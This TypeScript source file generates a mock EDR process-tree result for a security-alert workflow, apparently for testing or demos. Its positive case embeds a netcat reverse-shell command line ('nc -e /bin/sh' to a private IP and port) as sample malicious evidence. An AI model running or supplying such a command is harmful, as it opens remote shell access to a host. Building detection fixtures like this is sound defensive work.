import {
  MockScenarioConfig,
  ScenarioMode,
  UnifiedInteractionResponse
} from '../types/unified-contract';
import {
  generateSpanId,
  generateTimestamp,
  generateTraceId,
  getDeterministicId
} from './utils';

export function getEDRInteraction(config: MockScenarioConfig): UnifiedInteractionResponse {
  const isPositive = config.mode === ScenarioMode.POSITIVE;
  const traceRootSeed = `${config.scenarioId}:${config.mode}:${config.targetAsset}`;
  const sourceSeed = `${traceRootSeed}:EDR`;
  const timestamp = generateTimestamp(sourceSeed, 1);

  return {
    metadata: {
      source: 'EDR',
      timestamp,
      queryContext: {
        taskId: getDeterministicId(`${config.scenarioId}:${config.targetAsset}`, 'task'),
        requesterAgentId: 'agent-flow-coordinator',
        params: {
          hostname: config.targetAsset,
          scan_type: 'process_tree'
        }
      }
    },
    evidence: {
      type: 'HOST_BEHAVIOR',
      subject: {
        id: config.targetAsset,
        type: 'HOSTNAME',
        details: {
          os: 'Linux Ubuntu 22.04',
          agent_version: '3.4.1'
        }
      },
      content: {
        normalizedData: {
          process_name: isPositive ? 'nc' : 'nginx',
          pid: isPositive ? 4123 : 1144,
          parent_pid: 1,
          command_line: isPositive ? 'nc -e /bin/sh 10.0.0.5 4444' : '/usr/sbin/nginx -g daemon off;',
          user: isPositive ? 'www-data' : 'root',
          hash: isPositive ? 'malicious_hash_sample' : 'known_good_hash_nginx'
        }
      }
    },
    risk: {
      level: isPositive ? 'HIGH' : 'CLEAN',
      score: isPositive ? 85 : 0,
      confidence: 95,
      factors: isPositive
        ? ['Reverse shell signature detected', 'Suspicious parent process relationship']
        : ['Verified digital signature', 'Whitelisted binary']
    },
    trace: {
      traceId: generateTraceId(traceRootSeed),
      spanId: generateSpanId(sourceSeed),
      callChain: ['flow-coordinator', 'edr-adapter', 'edr-query-engine']
    },
    visual_hint: {
      renderType: isPositive ? 'TIMELINE_EVENT' : 'LOG_STREAM',
      color: isPositive ? '#FF4500' : '#808080',
      icon: 'server-security',
      animation: isPositive ? 'FLASH' : 'NONE',
      description: isPositive ? 'Suspicious shell spawned from web server' : 'Process running within normal parameters'
    },
    status: {
      phase: 'CORRELATE',
      state: isPositive ? 'FOUND' : 'BENIGN',
      message: isPositive ? 'EDR matched suspicious process tree' : 'EDR process tree mapped to baseline',
      updatedAt: timestamp
    }
  };
}
